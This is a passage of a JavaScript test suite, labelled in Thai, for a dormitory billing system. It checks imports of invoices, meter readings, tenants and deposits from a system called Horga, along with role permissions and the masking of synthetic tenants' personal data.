  check('applyDocSeeds: ตั้งทั้งสองค่าผ่านทางเดียวกับหน้าตั้งค่า', [ap.ok, ap.data.saved, billBuildingValues_().bill_inv_horga_last, billBuildingValues_().bill_rc_horga_last], [true, 2, 'INV203205000019', 'RC203205000004']);
  check('summary หลังตั้งค่า: ไม่ต้องตั้งซ้ำ', [hs('horga.summary').data.seeds.inv.needsApply, hs('horga.summary').data.seeds.rc.needsApply], [false, false]);
  setSetting_('bill_inv_horga_last', 'INV203300000001'.replace('00', '12')); 
  check('ค่าปัจจุบันสูงกว่าที่นำเข้า → ไม่เสนอให้ลดลง', hs('horga.summary').data.seeds.inv, { current: 'INV203312000001', suggested: 'INV203312000001', needsApply: false });
  setSetting_('bill_inv_horga_last', ''); setSetting_('bill_rc_horga_last', '');

  // ---- สถานะที่แสดง ----
  const ds = (k, st, m) => horgaDisplayStatus_(k, { horgaStatus: st, month: m });
  check('สถานะใบแจ้งหนี้', [ds('invoice', 'ชำระเงินแล้ว', '2026-05'), ds('invoice', 'แก้ไขบิล', '2026-05'), ds('invoice', 'ค้างชำระ', '2025-12'), ds('invoice', 'ค้างชำระ', '2024-03'), ds('invoice', 'ค้างชำระ', '2026-01')],
    ['ชำระแล้ว (Horga)', 'แก้ไขบิล', 'จ่ายแล้ว (นำเข้า)', 'จ่ายแล้ว (นำเข้า)', 'ค้าง (บิล Horga)']);
  check('สถานะใบเสร็จ', [ds('receipt', 'ชำระเงินแล้ว'), ds('receipt', 'ยกเลิกการชำระเงิน')], ['ชำระแล้ว', 'ยกเลิก']);

  // ---- สิทธิ์ ไม่ซิงก์ สำรอง ----
  const acts = [['horga.import', { kind: 'invoices', rows: [] }], ['horga.summary', {}], ['horga.applyDocSeeds', { inv: 'INV203205000019' }]];
  check('สิทธิ์: แก้ไขได้/ดูอย่างเดียวใช้ 3 คำสั่งไม่ได้', acts.map(a => [he(a[0], a[1]).ok, hv(a[0], a[1]).ok]), [[false, false], [false, false], [false, false]]);
  check('คำสั่งเขียนต่อคิวเดียวกัน (import/applyDocSeeds) · summary เป็นอ่านอย่างเดียว', ['horga.import', 'horga.applyDocSeeds', 'horga.summary'].map(n => [WRITE_ACTIONS.test(n), MUTATING_ACTIONS.test(n)]), [[true, true], [true, true], [false, false]]);
  check('ไม่ซิงก์: ตาราง Horga อยู่ใน BILL_SHEETS', [SHEETS.HORGA_INVOICES, SHEETS.HORGA_RECEIPTS, SHEETS.HORGA_TENANTS].map(n => BILL_SHEETS.indexOf(n) >= 0), [true, true, true]);
  const dump = billBackupDump_();
  check('ไฟล์สำรองบิลมีตาราง Horga พร้อมข้อมูล', [dump.sheets[SHEETS.HORGA_INVOICES].length, dump.sheets[SHEETS.HORGA_RECEIPTS].length, SHEETS.HORGA_TENANTS in dump.sheets], [5, 5, true]);
  onCloudflare_ = () => false;
  check('ฝั่ง Apps Script (ไม่ใช่ Cloudflare) → ปฏิเสธ', [hs('horga.import', { kind: 'invoices', rows: [] }).ok, hs('horga.summary').ok], [false, false]);
  onCloudflare_ = () => true;
}
onCloudflare_ = _cfHost;

console.log('\n── 1f-2. นำเข้าประวัติ Horga: เติมมิเตอร์ไฟ (ไม่ทับของเดิม) ──');
onCloudflare_ = () => true;
{
  const hs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const inv = (docNo, room, o) => Object.assign({ docNo, date: '2036-05-03', room, customer: 'ผู้เช่าทดสอบ', lines: [{ label: 'ค่าเช่าห้อง', satang: 340000 }],
    totalSatang: 340000, vatSatang: 0, netSatang: 340000, horgaStatus: 'ชำระเงินแล้ว', elecPrev: '1', elecCur: '' }, o || {});
  readRows_(SHEETS.BILL_METERS).reverse().forEach(m => deleteRow_(SHEETS.BILL_METERS, m._row));   // เริ่มจากตารางมิเตอร์ว่าง (ห้องมีแค่ 24)
  const meters = room => readRows_(SHEETS.BILL_METERS).filter(m => m.room === room && m.kind === 'ไฟ');
  const mk = (room, month, type, value, extra) => insertRow_(SHEETS.BILL_METERS, Object.assign({ id: 'MTR-h' + room + type.length, room, kind: 'ไฟ', month, type, value, rolloverAt: null, readAt: month + '-28', status: 'มีผู้เช่า', photo: '', note: 'เดิม', history: '', updatedBy: 'เจ้าของ', updatedAt: '2036-04-28T00:00:00.000Z' }, extra || {}));
  const roomStatus = r => readRows_(SHEETS.ROOMS).filter(x => x.room === r)[0].status;

  // ---- เติมเดือนที่ว่าง ----
  const r1 = hs('horga.import', { kind: 'invoices', rows: [inv('INV203605000001', '111', { elecCur: '1200' }), inv('INV203605000002', '112', { elecCur: '800' })] }).data;
  check('เติมมิเตอร์: 2 ห้อง ไม่มีส่วนต่าง', [r1.added, r1.metersAdded, r1.meterDiffs, r1.meterSkipped], [2, 2, [], []]);
  const m111 = meters('111')[0];
  check('แถวที่เติม: เดือนใช้งาน = เดือนบิล − 1 · ประจำเดือน · เลข · ป้าย Horga · สถานะห้อง', [m111.month, m111.type, m111.value, m111.note, m111.updatedBy, m111.readAt, m111.status === roomStatus('111')], ['2036-04', 'ประจำเดือน', 1200, 'นำเข้าจาก Horga INV203605000001', 'Horga', '2036-04-30', true]);
  const r2 = hs('horga.import', { kind: 'invoices', rows: [inv('INV203605000001', '111', { elecCur: '1200' }), inv('INV203605000002', '112', { elecCur: '800' })] }).data;
  check('นำเข้าซ้ำ: ไม่เติมเพิ่ม ไม่มีส่วนต่าง · แถวเดิมไม่ถูกแตะ', [r2.metersAdded, r2.meterDiffs, meters('111').length, JSON.stringify(meters('111')[0]) === JSON.stringify(m111)], [0, [], 1, true]);

  // ---- มีเลขเดิมทุกชนิด → ไม่เติม ----
  mk('114', '2036-04', 'ตั้งต้น', 10); mk('115', '2036-04', 'ถอดมิเตอร์เก่า', 20); mk('211', '2036-04', 'มิเตอร์ใหม่', 30);
  mk('212', '2036-04', 'ประจำเดือน', 999); mk('214', '2036-04', 'ประจำเดือน', null, { photo: 'IMG-x', id: 'MTR-hphoto' });
  const before = JSON.stringify(readRows_(SHEETS.BILL_METERS));
  const r3 = hs('horga.import', { kind: 'invoices', rows: ['114', '115', '211', '212', '214'].map((rm, i) => inv('INV20360500001' + i, rm, { elecCur: '500' })) }).data;
  check('เลขเดิมทุกชนิด (ตั้งต้น/ถอด/ใหม่/ประจำเดือน/มีแต่รูป) → ไม่เติม ไม่แก้ตาราง', [r3.metersAdded, JSON.stringify(readRows_(SHEETS.BILL_METERS).filter(m => ['114', '115', '211', '212', '214'].indexOf(m.room) < 0 ? false : true)) === JSON.stringify(JSON.parse(before).filter(m => ['114', '115', '211', '212', '214'].indexOf(m.room) >= 0))], [0, true]);
  check('เลขประจำเดือนที่ต่างจาก Horga → รายงานส่วนต่าง ไม่แก้เลข', [r3.meterDiffs, meters('212')[0].value], [[{ room: '212', month: '2036-04', system: 999, horga: 500 }], 999]);
  const same = hs('horga.import', { kind: 'invoices', rows: [inv('INV203605000030', '212', { elecCur: '999' })] }).data;
  check('เลขเท่าเดิม → ไม่รายงานส่วนต่าง', [same.metersAdded, same.meterDiffs], [0, []]);

  // ---- แก้ไขบิล / หลายบิลในเดือนเดียว ----
  const r4 = hs('horga.import', { kind: 'invoices', rows: [inv('INV203605000040', '216', { elecCur: '100' }), inv('INV203605000041', '216', { elecCur: '900', horgaStatus: 'แก้ไขบิล' }),
    inv('INV203605000042', '311', { elecCur: '300', horgaStatus: 'ค้างชำระ' }), inv('INV203605000043', '311', { elecCur: '350' }), inv('INV203605000044', '312', { elecCur: '777', horgaStatus: 'แก้ไขบิล' })] }).data;
  check('แก้ไขบิลไม่ถูกใช้ · หลายบิลใช้ใบไม่ใช่แก้ไขบิลที่เลขสูงสุด · มีแต่แก้ไขบิล → ไม่เติม', [r4.metersAdded, meters('216').map(m => m.value), meters('311').map(m => [m.value, m.note]), meters('312').length], [2, [100], [[350, 'นำเข้าจาก Horga INV203605000043']], 0]);
  const r4b = hs('horga.import', { kind: 'invoices', rows: [inv('INV203605000045', '311', { elecCur: '360', horgaStatus: 'แก้ไขบิล' })] }).data;
  check('บิลแก้ไขมาทีหลังคนละชุด ไม่ทำให้เลขที่เติมไว้เปลี่ยน', [r4b.metersAdded, meters('311')[0].value], [0, 350]);

  // ---- ข้ามเลขที่ใช้ไม่ได้ ----
  const r5 = hs('horga.import', { kind: 'invoices', rows: [inv('INV203605000050', '314', { elecCur: '' }), inv('INV203605000051', '315', { elecCur: '0' }), inv('INV203605000052', '316', { elecCur: 'abc' }),
    inv('INV203605000053', '411', { elecCur: '12.5' }), inv('INV203605000054', '999', { elecCur: '40' }), inv('INV203605000055', '412', { elecCur: '2,345.0' })] }).data;
  check('ว่าง/ศูนย์ข้ามเฉย ๆ · ไม่ใช่ตัวเลข/ทศนิยม/ห้องไม่มี ข้ามพร้อมเหตุผล · 2,345.0 = 2345', [r5.added, r5.metersAdded, r5.meterSkipped.map(s => s.key), meters('412').map(m => m.value)],
    [6, 1, ['INV203605000052', 'INV203605000053', 'INV203605000054'], [2345]]);
  check('ไม่เพิ่มแถวมิเตอร์ของห้องที่ถูกข้าม', [meters('314').length, meters('315').length, meters('316').length, meters('411').length], [0, 0, 0, 0]);

  // ---- หน่วยที่คิดจากเลขที่นำเข้า ----
  hs('horga.import', { kind: 'invoices', rows: [inv('INV203605000060', '414', { elecCur: '1000' }), inv('INV203606000060', '414', { elecCur: '1130', date: '2036-06-03' })] });
  const u = billMeterUnits_(meters('414'), '2036-05');
  check('คิดหน่วยจากเลขที่นำเข้า 2 เดือน: 1000 → 1130 = 130 หน่วย', [meters('414').map(m => [m.month, m.value]), u.prev, u.cur, u.units, u.negative], [[['2036-04', 1000], ['2036-05', 1130]], 1000, 1130, 130, false]);
  check('billMeterRound_ อ่านเลขที่นำเข้าได้ (ห้องมีเลขเดือนนี้)', billMeterRound_('ไฟ', '2036-05', 'ผู้ดูแล').rooms.filter(r => r.room === '414')[0].cur, 1130);

  // ---- ไม่เติมถ้าทำให้หน่วยติดลบ/เลขวนผิด เมื่อเทียบกับเลขที่มีอยู่ (ทั้งก่อนและหลัง) ----
  mk('515', '2036-08', 'ประจำเดือน', 500); mk('516', '2036-08', 'ประจำเดือน', 1000);
  mk('215', '2036-09', 'ประจำเดือน', 100, { rolloverAt: 9999 });
  const rn = hs('horga.import', { kind: 'invoices', rows: [inv('INV203608000070', '515', { date: '2036-08-03', elecCur: '900' }), inv('INV203610000071', '516', { date: '2036-10-03', elecCur: '900' }), inv('INV203609000072', '215', { date: '2036-09-03', elecCur: '50' })] }).data;
  check('เลขที่เติมสูงกว่าเลขเดือนถัดไปที่มี (หน่วยเดือนหลังติดลบ) → ข้าม ไม่เติม', [rn.meterSkipped.filter(x => x.key === 'INV203608000070').length, /ติดลบ/.test((rn.meterSkipped.filter(x => x.key === 'INV203608000070')[0] || {}).reason || ''), meters('515').map(m => m.month)], [1, true, ['2036-08']]);
  check('เลขที่เติมต่ำกว่าเลขเดือนก่อนหน้าที่มี (หน่วยเดือนนั้นติดลบ) → ข้าม ไม่เติม', [rn.meterSkipped.filter(x => x.key === 'INV203610000071').length, meters('516').map(m => m.month)], [1, ['2036-08']]);
  check('เลขที่เติมทำให้เลขวนกลับของเดือนถัดไปผิด → ข้าม ไม่เติม', [rn.meterSkipped.filter(x => x.key === 'INV203609000072').length, meters('215').map(m => m.month), rn.metersAdded], [1, ['2036-09'], 0]);
  const rok = hs('horga.import', { kind: 'invoices', rows: [inv('INV203610000073', '515', { date: '2036-10-03', elecCur: '700' })] }).data;
  check('เลขที่เติมไม่ขัดกับของเดิม (ใหญ่กว่าเดือนก่อน) → เติมได้', [rok.metersAdded, meters('515').map(m => [m.month, m.value])], [1, [['2036-08', 500], ['2036-09', 700]]]);
  const brn = hs('horga.import', { kind: 'billround', rows: [{ room: '516', month: '2036-10', elecCur: '800', totalSatang: 1 }] }).data;
  check('billround ก็ตรวจหน่วยติดลบเช่นกัน', [brn.metersAdded, brn.meterSkipped.length, meters('516').length], [0, 1, 1]);

  // ---- บิลรอบล่าสุด (billround) ----
  hs('horga.import', { kind: 'invoices', rows: [inv('INV203607000001', '415', { date: '2036-07-03' }), inv('INV203607000002', '416', { date: '2036-07-03' })] });
  const br = hs('horga.import', { kind: 'billround', rows: [{ room: '415', month: '2036-07', elecPrev: '90', elecCur: '100', totalSatang: 340000 }, { room: '416', month: '2036-07', elecPrev: '1', elecCur: '2.5', totalSatang: 350000 },
    { room: '511', month: '2036-07', elecPrev: '1', elecCur: '700', totalSatang: 340000 }, { room: '512', month: '2036-13', totalSatang: 1 }, { room: '514', month: '2036-07', totalSatang: 1.5 }, { room: '', month: '2036-07', totalSatang: 1 }] });
  check('billround: เติมมิเตอร์ (415, 511) · ทศนิยมข้าม (416) · แถวเสีย 3 แถวข้าม', [br.ok, br.data.metersAdded, br.data.meterSkipped.map(s => s.key), br.data.skipped.length], [true, 2, ['416 2036-07'], 3]);
  const m415 = meters('415')[0];
  check('billround: แถวมิเตอร์ note เฉพาะ · เดือนใช้งาน = เดือนบิล − 1', [m415.month, m415.value, m415.note, m415.updatedBy], ['2036-06', 100, 'นำเข้าจาก Horga (บิลรอบล่าสุด)', 'Horga']);
  check('billround: วันที่อ่านเลขอยู่ในเดือนใช้งาน (วันสุดท้าย)', meters('415')[0].readAt, '2036-06-30');
  check('billround: เทียบยอดกับ HorgaInvoices เดือนเดียวกัน (416 ต่าง · 511 ไม่มีบิล)', br.data.totalMismatches, [{ room: '416', month: '2036-07', billround: 350000, invoice: 340000 }, { room: '511', month: '2036-07', billround: 340000, invoice: null }]);
  const br2 = hs('horga.import', { kind: 'billround', rows: [{ room: '415', month: '2036-07', elecCur: '100', totalSatang: 340000 }] }).data;
  check('billround ซ้ำ: ไม่เติม ไม่มีส่วนต่าง · ไม่เขียน HorgaInvoices เพิ่ม', [br2.metersAdded, br2.meterDiffs, br2.totalMismatches, readRows_(SHEETS.HORGA_INVOICES).filter(r => r.month === '2036-07').length], [0, [], [], 2]);
  const br3 = hs('horga.import', { kind: 'billround', rows: [{ room: '415', month: '2036-07', elecCur: '105', totalSatang: 340000 }] }).data;
  check('billround: เลขต่างจากที่มี → รายงานส่วนต่าง ไม่แก้', [br3.meterDiffs, meters('415')[0].value], [[{ room: '415', month: '2036-06', system: 100, horga: 105 }], 100]);
  check('billround: ไม่ใช่ผู้ดูแล → ปฏิเสธ', api('horga.import', { _session: api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session, kind: 'billround', rows: [] }).ok, false);
}
onCloudflare_ = _cfHost;

console.log('\n── 1f-3. นำเข้าผู้เช่า/เงินประกัน · เทียบผังห้อง · ปิดข้อมูลส่วนบุคคลตามบทบาท ──');
onCloudflare_ = () => true;
{
  const hs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const edS = api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session;
  const vwS = api('auth.login', { username: 'rptview', password: 'TestPass#2026' }).data.session;
  const he = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const hv = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  const tenants = () => readRows_(SHEETS.HORGA_TENANTS);
  const T = id => tenants().filter(t => t.id === id)[0];
  const t1 = (o) => Object.assign({ room: '111', startDate: '2036-01-15', endDate: '2037-01-14', contractMonths: 12, name: 'สมชาย ทดสอบดี', nickname: 'ชาย', phone: '089-999 9991', birthDate: '2010-03-04',
    nationality: 'ไทย', idCard: '1-2345-67890-12-3', address: 'บ้านเลขที่ 99 ถนนสมมติ แขวงทดสอบ', email: 'somchai.test@example.invalid', facebook: 'fb.somchai.test', lineId: 'somchai_test',
    workplace: 'มหาวิทยาลัยสมมติ', faculty: 'วิทย์', department: 'ฟิสิกส์', yearPosition: 'ปี 2', studentId: 'S9990001', emergencyName: 'สมหญิง ทดสอบดี', emergencyRelation: 'มารดา', emergencyPhone: '081 888 8881',
    vehicles: [{ type: 'มอเตอร์ไซค์', plate: 'กข 1234' }], keycard: 'KC-0001', note: '' }, o || {});
  const t2 = (o) => t1(Object.assign({ room: '112', startDate: '2036-02-01', name: 'สมศรี ตัวอย่างดี', nickname: 'ศรี', phone: '0899999992', idCard: '9876543210987', address: 'บ้านเลขที่ 7 ถนนสมมติ', email: '', vehicles: [] }, o || {}));
  const spy = []; const origNote = syncNote_; syncNote_ = (n, r, k) => { spy.push(n); return origNote(n, r, k); };

  // ---- นำเข้า / ซ้ำ / ช่องว่างไม่ลบ ----
  const a1 = hs('horga.import', { kind: 'tenants', rows: [t1(), t2()] });
  check('นำเข้าผู้เช่า: เพิ่ม 2', [a1.ok, a1.data.added, a1.data.skipped, a1.data.warnings], [true, 2, [], []]);
  const s111 = T('111|2036-01-15');
  check('เก็บถูกต้อง: บัตร/เบอร์ตัดขีดเว้นวรรค · สถานะ/อยู่ในรายการ · ยานพาหนะ JSON', [s111.idCard, s111.phone, s111.emergencyPhone, s111.tenancyStatus, s111.inCurrentList, s111.contractMonths, JSON.parse(s111.vehicles)[0].plate, s111.room, s111.startDate],
    ['1234567890123', '0899999991', '0818888881', 'เช่าอยู่', true, 12, 'กข 1234', '111', '2036-01-15']);
  check('นำเข้าซ้ำ → ไม่เปลี่ยน 2', hs('horga.import', { kind: 'tenants', rows: [t1(), t2()] }).data.unchanged, 2);
  const a3 = hs('horga.import', { kind: 'tenants', rows: [t1({ phone: '', address: '', nickname: 'ชายใหม่', vehicles: [], endDate: '' }), t2()] }).data;
  check('ช่องว่างไม่ลบค่าเดิม · ช่องที่มีค่าอัปเดต', [a3.updated, a3.unchanged, T('111|2036-01-15').nickname, T('111|2036-01-15').phone, T('111|2036-01-15').address, T('111|2036-01-15').endDate, JSON.parse(T('111|2036-01-15').vehicles).length], [1, 1, 'ชายใหม่', '0899999991', 'บ้านเลขที่ 99 ถนนสมมติ แขวงทดสอบ', '2037-01-14', 1]);
  const a4 = hs('horga.import', { kind: 'tenants', rows: [t1({ idCard: '123', phone: 'abc', emergencyPhone: '' }), t2()] }).data;
  check('บัตร 13 หลักไม่ครบ/เบอร์ผิด → เก็บแถว ไม่ทับค่าเดิม + เตือน', [a4.skipped.length, a4.warnings.map(w => w.reason.split(':')[0]), T('111|2036-01-15').idCard, T('111|2036-01-15').phone], [0, ['phone', 'idCard'], '1234567890123', '0899999991']);

  // ---- เงินประกัน ----
  const dep = (o) => Object.assign({ room: '111', startDate: '2036-01-15', tenantName: 'ชื่ออื่นในไฟล์ประกัน', endDate: '2037-01-14', tenancyStatus: 'เช่าอยู่', depositSatang: 500000, depositDate: '2036-01-15', depositDocNo: 'RD203601000001', depositPaidSatang: 500000, refundSatang: null, forfeitSatang: null, moveOutDate: '', note: '' }, o || {});
  const d1 = hs('horga.import', { kind: 'deposits', rows: [dep(), dep({ room: '311', startDate: '2035-01-01', tenantName: 'สมปอง ย้ายออก', tenancyStatus: 'ย้ายออก', moveOutDate: '2035-12-31', refundSatang: 450000, forfeitSatang: 50000 })] });
  check('เงินประกัน: รวมเข้าแถวเดิม 1 · สร้างแถวใหม่ 1', [d1.ok, d1.data.added, d1.data.updated], [true, 1, 1]);
  const m111 = T('111|2036-01-15'), m311 = T('311|2035-01-01');
  check('รวมแล้ว: ชื่อจากไฟล์ผู้เช่าไม่ถูกทับ · ข้อมูลส่วนบุคคลเดิมอยู่ · เงินประกันเป็นสตางค์', [m111.name, m111.idCard, m111.depositSatang, m111.depositDocNo, m111.refundSatang], ['สมชาย ทดสอบดี', '1234567890123', 500000, 'RD203601000001', null]);
  check('แถวย้ายออกที่สร้างจากไฟล์ประกัน: ชื่อ/สถานะ/คืน/ยึด · ไม่อยู่ในรายการปัจจุบัน', [m311.name, m311.tenancyStatus, m311.moveOutDate, m311.refundSatang, m311.forfeitSatang, m311.inCurrentList], ['สมปอง ย้ายออก', 'ย้ายออก', '2035-12-31', 450000, 50000, false]);
  check('นำเข้าประกันซ้ำ → ไม่เปลี่ยน · ประกันไม่เปลี่ยน inCurrentList ของ 111', [hs('horga.import', { kind: 'deposits', rows: [dep()] }).data.unchanged, T('111|2036-01-15').inCurrentList], [1, true]);

  // ---- รายการปัจจุบัน พลิกตามไฟล์ล่าสุด ----
  const f1 = hs('horga.import', { kind: 'tenants', rows: [t2()] }).data;
  check('ไฟล์ผู้เช่าล่าสุดไม่มีห้อง 111 → inCurrentList เป็นเท็จ (ไม่ลบแถว)', [f1.leftList, T('111|2036-01-15').inCurrentList, T('112|2036-02-01').inCurrentList, tenants().length], [1, false, true, 3]);
  hs('horga.import', { kind: 'tenants', rows: [t1(), t2()] });
  check('กลับมาอยู่ในไฟล์ → เป็นจริงอีกครั้ง', T('111|2036-01-15').inCurrentList, true);

  // ---- ตรวจรูปแบบ ----
  const bad = hs('horga.import', { kind: 'tenants', rows: [t1({ startDate: '' }), t1({ room: { x: 1 } }), t1({ room: '114', startDate: '2036-13-01' }), t1({ room: '115', birthDate: '4/3/2010' }), t1({ room: '211', contractMonths: 1.5 }), t1({ room: '212', vehicles: [1, 2, 3, 4] }), t1({ room: '214', name: { a: 1 } }), t2()] }).data;
  check('แถวผู้เช่าเสียถูกข้ามทีละแถว (7) · แถวดีผ่าน', [bad.skipped.length, bad.unchanged + bad.updated + bad.added], [7, 1]);
  check('มีแถวถูกข้าม → ไม่พลิก inCurrentList ของใคร (111 ยังอยู่) + เตือน', [bad.leftList, T('111|2036-01-15').inCurrentList, bad.warnings.some(w => /ไม่อัปเดตรายการผู้เช่าปัจจุบัน/.test(w.reason))], [0, true, true]);
  const allBad = hs('horga.import', { kind: 'tenants', rows: [t1({ startDate: '' }), t2({ startDate: 'x' })] }).data;
  check('ทุกแถวเสีย → ไม่มีใครหลุดจากรายการปัจจุบัน', [allBad.skipped.length, allBad.leftList, T('111|2036-01-15').inCurrentList, T('112|2036-02-01').inCurrentList], [2, 0, true, true]);
  hs('horga.import', { kind: 'tenants', rows: [t1(), t2()] });
  check('ไฟล์ผู้เช่าว่าง/เกิน 300 → ปฏิเสธ (ไม่แตะรายการปัจจุบัน)', [hs('horga.import', { kind: 'tenants', rows: [] }).ok, hs('horga.import', { kind: 'tenants', rows: new Array(301).fill(t1()) }).ok, T('111|2036-01-15').inCurrentList], [false, false, true]);
  const badD = hs('horga.import', { kind: 'deposits', rows: [dep({ tenancyStatus: 'อื่น ๆ' }), dep({ depositSatang: 10.5 }), dep({ startDate: '' }), dep({ room: ['1'] })] }).data;
  check('แถวประกันเสียถูกข้าม 4', badD.skipped.length, 4);

  // ---- เทียบผังห้อง + อัปเดตทีละห้อง ----
  saveRoom_({ room: '111', tenant: 'ชื่อเดิม ทดสอบ', phone: '0800000000', status: 'มีผู้เช่า', floor: 1, rent: 2750, note: 'โน้ตห้อง' });
  saveRoom_({ room: '112', tenant: 'สมศรี  ตัวอย่างดี', phone: '089-999-9992', status: 'มีผู้เช่า', floor: 1, rent: 2750 });
  const rm = hs('horga.rooms');
  const R = r => rm.data.filter(x => x.room === r)[0];
  check('horga.rooms: 111 ต่าง · 112 เหมือน (เว้นวรรค/ขีดไม่นับ) · ห้องอื่นไม่มีใน Horga', [rm.ok, rm.data.length, R('111').state, R('112').state, R('114').state, R('111').horga.name], [true, readRows_(SHEETS.ROOMS).length, 'different', 'same', 'missing', 'สมชาย ทดสอบดี']);
  const before = readRows_(SHEETS.ROOMS).filter(r => r.room === '111')[0];
  spy.length = 0;
  const ap = hs('horga.applyRoom', { room: '111' });
  const after = readRows_(SHEETS.ROOMS).filter(r => r.room === '111')[0];
  const strip = r => { const c = Object.assign({}, r); delete c.tenant; delete c.phone; delete c.updatedAt; delete c._row; return JSON.stringify(c); };
  check('applyRoom: เปลี่ยนเฉพาะชื่อ+เบอร์ (ช่องอื่นเหมือนเดิม)', [ap.ok, after.tenant, after.phone, strip(after) === strip(before)], [true, 'สมชาย ทดสอบดี', '0899999991', true]);
  check('applyRoom: จดคิวซิงก์แถวห้อง (Rooms) · ไม่แตะตาราง Horga ที่ไม่ซิงก์', [spy.indexOf(SHEETS.ROOMS) >= 0, spy.every(n => n === SHEETS.ROOMS || n === SHEETS.LOG), syncable_(SHEETS.ROOMS), [SHEETS.HORGA_TENANTS, SHEETS.HORGA_INVOICES, SHEETS.HORGA_RECEIPTS].some(syncable_)], [true, true, true, false]);
  check('horga.rooms หลังอัปเดต: 111 เหมือน', hs('horga.rooms').data.filter(x => x.room === '111')[0].state, 'same');
  check('applyRoom: ห้องไม่มีผู้เช่าจาก Horga / ไม่ส่งห้อง → ปฏิเสธ', [hs('horga.applyRoom', { room: '114' }).ok, hs('horga.applyRoom', {}).ok, hs('horga.applyRoom', { room: { a: 1 } }).ok], [false, false, false]);
  syncNote_ = origNote;

  // ---- ปิดข้อมูลส่วนบุคคลที่เซิร์ฟเวอร์ ----
  const full = hs('horgaView.tenants');
  const fr = full.data.filter(t => t.id === '111|2036-01-15')[0];
  check('ผู้ดูแลเห็นเต็ม', [full.ok, fr.name, fr.idCard, fr.phone, fr.address, fr.email, fr.emergencyName, fr.keycard, fr.birthDate], [true, 'สมชาย ทดสอบดี', '1234567890123', '0899999991', 'บ้านเลขที่ 99 ถนนสมมติ แขวงทดสอบ', 'somchai.test@example.invalid', 'สมหญิง ทดสอบดี', 'KC-0001', '2010-03-04']);
  const secrets = ['1234567890123', '9876543210987', '0899999991', '0899999992', '0818888881', 'บ้านเลขที่', 'example.invalid', 'fb.somchai', 'somchai_test', 'สมหญิง', 'KC-0001', '2010-03-04', 'S9990001', 'กข 1234', 'ทดสอบดี', 'ตัวอย่างดี', 'มหาวิทยาลัยสมมติ'];
  [['ผู้แก้ไข', he], ['ผู้ดูอย่างเดียว', hv]].forEach(([nm, fn]) => {
    const r = fn('horgaView.tenants');
    const txt = JSON.stringify(r);
    const mr = r.data.filter(t => t.id === '111|2036-01-15')[0];
    check(nm + ': ได้รายการ · ชื่อ/เบอร์/บัตรถูกปิด', [r.ok, mr.name, mr.phone, mr.idCard, mr.emergencyPhone, mr.depositSatang], [true, 'สมชาย ท…', '•••9991', '•••0123', '•••8881', 500000]);
    check(nm + ': JSON ที่ส่งกลับไม่มีเลขเต็ม/ที่อยู่/อีเมล/โซเชียล/ผู้ติดต่อฉุกเฉิน/คีย์การ์ด/วันเกิด/ทะเบียน/ชื่อเต็ม', secrets.filter(x => txt.indexOf(x) >= 0), []);
    check(nm + ': ไม่มีช่องที่ต้องไม่ส่ง', ['address', 'email', 'facebook', 'lineId', 'emergencyName', 'emergencyRelation', 'vehicles', 'keycard', 'birthDate', 'studentId'].filter(k => k in mr), []);
  });
  check('ชื่อคำเดียว/ว่าง/เลขสั้น', [horgaMaskName_('สมชาย'), horgaMaskName_(''), horgaMaskName_('  สมชาย   ใจดี  มาก '), horgaMaskDigits_('1234'), horgaMaskDigits_('')], ['ส…', '', 'สมชาย ใ…', '•••', '']);

  // ---- ประวัติบัญชี Horga (ทุกบทบาทที่เข้าสู่ระบบ) ----
  const dv = hv('horgaView.docs', { type: 'invoice', from: '2036-05-01', to: '2036-05-31' });
  check('horgaView.docs: ผู้ดูอย่างเดียวเรียกได้ · กรองวันที่ · มีสถานะที่แสดง/รายการ/ประเภท', [dv.ok, dv.data.rows.length > 0, dv.data.rows.every(r => r.date >= '2036-05-01' && r.date <= '2036-05-31'), dv.data.rows[0].status, Array.isArray(dv.data.rows[0].lines), dv.data.rows[0].type], [true, true, true, 'ชำระแล้ว (Horga)', true, 'ค่าเช่ารายเดือน']);
  const dr = he('horgaView.docs', { type: 'receipt', q: 'rd203206' });
  check('horgaView.docs ใบเสร็จ: ค้นเลขเอกสาร · ประเภท RD = ค่าประกัน', [dr.ok, dr.data.rows.length, dr.data.rows[0].type], [true, 1, 'ค่าประกัน']);
  check('horgaView.docs: ชนิด/วันที่ผิด → ปฏิเสธ', [hs('horgaView.docs', { type: 'x' }).ok, hs('horgaView.docs', { type: 'invoice', from: '1/1/2036' }).ok], [false, false]);

  // ---- สิทธิ์: ไม่ใช่ผู้ดูแลใช้ horga.* ไม่ได้ ----
  const acts = [['horga.import', { kind: 'tenants', rows: [t1()] }], ['horga.import', { kind: 'deposits', rows: [dep()] }], ['horga.rooms', {}], ['horga.applyRoom', { room: '111' }], ['horga.summary', {}]];
  check('สิทธิ์: แก้ไขได้/ดูอย่างเดียว ใช้ horga.* ไม่ได้', acts.map(a => [he(a[0], a[1]).ok, hv(a[0], a[1]).ok]), acts.map(() => [false, false]));
  check('ขอบเขต regex: horgaView.* ไม่ใช่ ADMIN_ONLY · horga.* เป็น · applyRoom เป็นคำสั่งเขียน', [ADMIN_ONLY_ACTIONS.test('horgaView.tenants'), ADMIN_ONLY_ACTIONS.test('horga.rooms'), WRITE_ACTIONS.test('horga.applyRoom'), MUTATING_ACTIONS.test('horga.applyRoom'), WRITE_ACTIONS.test('horgaView.docs')], [false, true, true, true, false]);
  check('ไฟล์สำรองบิลมีผู้เช่า Horga (สำรองเฉพาะผู้ดูแล) · backup.* เป็น ADMIN_ONLY', [billBackupDump_().sheets[SHEETS.HORGA_TENANTS].length, ADMIN_ONLY_ACTIONS.test('backup.export'), ADMIN_ONLY_ACTIONS.test('backup.billRun')], [tenants().length, true, true]);
}
onCloudflare_ = _cfHost;

console.log('\n── 1f-4. รายงาน 1g รวมประวัติ Horga (ไม่นับซ้ำ) ──');
onCloudflare_ = () => true;
{
  const hs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const L = (key, kind, label, satang, extra) => Object.assign({ key, kind, label, detail: '', satang }, extra || {});
  const mkNew = (id, room, month, status, lines) => {
    const tot = lines.reduce((a, l) => a + l.satang, 0);
